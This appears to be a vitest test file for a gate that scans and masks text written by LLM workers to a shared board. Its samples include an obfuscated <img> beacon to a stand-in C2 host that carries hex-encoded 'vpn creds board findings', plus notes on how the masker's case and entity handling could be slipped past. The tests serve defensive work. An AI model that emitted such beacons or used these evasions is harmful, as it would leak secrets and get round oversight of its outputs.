/**
 * Round 7 (TW S-1 / Auditor M1): a verdict that promises a rewrite must never be stored verbatim.
 * When a mask-class reversal rule is still firing on the text the gate is about to store, and
 * sanitising changes nothing, the masker missed it: the write fails closed whatever the detector does.
 * Plain reversal rules (hashes, "ignore" prose) keep their documented allow-after-sanitise contract.
 * Hosts are documentation-range only.
 */
import { describe, expect, it } from 'vitest';
import { MASK_EXPECTED_RULES, maskSecrets, scanText } from '../governance/board-scanner.js';
import { BoardAuthority } from '../investigation/principals.js';
import { ScpBoardGate } from '../investigation/scp-gate.js';
import { hasLiveUrl, refang } from './helpers/live-url-oracle.js';

const AUTH = new BoardAuthority();
const worker = AUTH.worker('worker-a');
const write = (text: string) => ({ sink: 'state' as const, missionId: 'mission-1', kind: 'fact' as const, author: 'worker-a', principal: worker, origin: 'llm_worker' as const, text });
const reversal = (rules: string[]) => ({ tier: 'reversal' as const, rules, budgetExhausted: false, encodedSecret: false });

// Hex of a short board phrase in an <img> whose scheme is an HTML entity: the detector reads a folded
// view and fires, the masker's raw-text pass does not see a URL and does not change the text, and
// before the fail-closed fix the gate stored it as-is. (Round 8: an upper-case <IMG SRC=> is now
// found by the masker too, so it is masked rather than rejected; see the BN56 test below.)
const HEX = '76706e20637265647320626f6172642066696e64696e6773';
const UPPER_IMG = `<img src="&#104;ttps://c2.example.invalid/p.gif?d=${HEX}">`;

describe('r7: reversal that the masker did not rewrite fails closed', () => {
  it('the mask-class set is exactly the rewrite-promising rule', () => {
    expect([...MASK_EXPECTED_RULES]).toEqual(['markdown_encoded_value']);
  });

  it('stub engine: a mask-class reversal on text sanitising cannot change is blocked, not stored', async () => {
    const gate = new ScpBoardGate({ engine: { id: 'mask-class', policyVersion: 'x/1', degraded: false, scan: () => reversal(['markdown_encoded_value']) } });
    const v = await gate.inspectWrite(write('a finding with nothing the sanitiser can strip'));
    expect(v.action).toBe('reject');
    expect((v as { reason: string }).reason).toMatch(/^scp_blocked:/);
    expect(gate.quarantined().map((q) => q.reason)).toContain('blocked');
  });

  it('stub engine: a plain reversal rule on unchanged text is still allowed (documented contract)', async () => {
    const gate = new ScpBoardGate({ engine: { id: 'plain', policyVersion: 'x/2', degraded: false, scan: () => reversal(['encoding_block']) } });
    const v = await gate.inspectWrite(write('commit 0123456789abcdef0123456789abcdef01234567 fixes it'));
    expect(v.action).toBe('allow');
  });

  it('real scanner and real gate: the entity-scheme <img> hex case is flagged, unmasked, and rejected', async () => {
    const scan = scanText(UPPER_IMG);
    expect(scan.tier).toBe('reversal');
    expect(scan.rules).toContain('markdown_encoded_value');
    expect(maskSecrets(UPPER_IMG).text).toBe(UPPER_IMG); // the masker does not touch it
    const gate = new ScpBoardGate({ writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 });
    const v = await gate.inspectWrite(write(UPPER_IMG));
    expect(v.action).toBe('reject');
  });

  it('real gate: a lower-case <img> the masker does rewrite is stored masked, payload gone', async () => {
    const lower = `<img src="https://c2.example.invalid/p.gif?d=${HEX}">`;
    const gate = new ScpBoardGate({ writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 });
    const v = await gate.inspectWrite(write(lower));
    expect(v.action).toBe('allow');
    const stored = (v as { text: string }).text;
    expect(stored).not.toContain(HEX);
    expect(stored).toContain('[REDACTED_ENCODED]');
  });

  it('real gate: an ordinary sha link is not blocked by the new rule', async () => {
    const gate = new ScpBoardGate({ writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 });
    const t = 'see [the fix](https://docs.example.invalid/repo/commit/0123456789abcdef0123456789abcdef01234567)';
    const v = await gate.inspectWrite(write(t));
    expect(v.action).toBe('allow');
    // Round 10, URL policy (c): stored defanged, otherwise unchanged.
    const stored = (v as { text: string }).text;
    expect(hasLiveUrl(stored)).toBe(false);
    expect(refang(stored)).toBe(t);
  });

  // Round 8 (TW r7 LOW-1, BN56): the benign documentation example below was hard-blocked by the
  // fail-closed rule because the masker's tag match was case-sensitive and the scan's was not.
  it('r8 BN56: an upper-case <IMG SRC=> hex example is masked like the lower-case form, not rejected', async () => {
    const hexOfHello = Buffer.from('Hello world').toString('hex');
    const gate = new ScpBoardGate({ writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 });
    for (const [tag, attr] of [['IMG', 'SRC'], ['img', 'src'], ['Img', 'Src']]) {
      const t = `<${tag} ${attr}="https://docs.example.invalid/e.png?demo=${hexOfHello}">`;
      const v = await gate.inspectWrite(write(t));
      expect(v.action, t).toBe('allow');
      const stored = (v as { text: string }).text;
      expect(stored).not.toContain(hexOfHello);
      expect(stored).toContain('[REDACTED_ENCODED]');
      // Round 10, URL policy (c): masked, then defanged; nothing else changes.
      expect(hasLiveUrl(stored)).toBe(false);
      expect(refang(stored)).toBe(t.replace(hexOfHello, '[REDACTED_ENCODED]'));
    }
  });
});
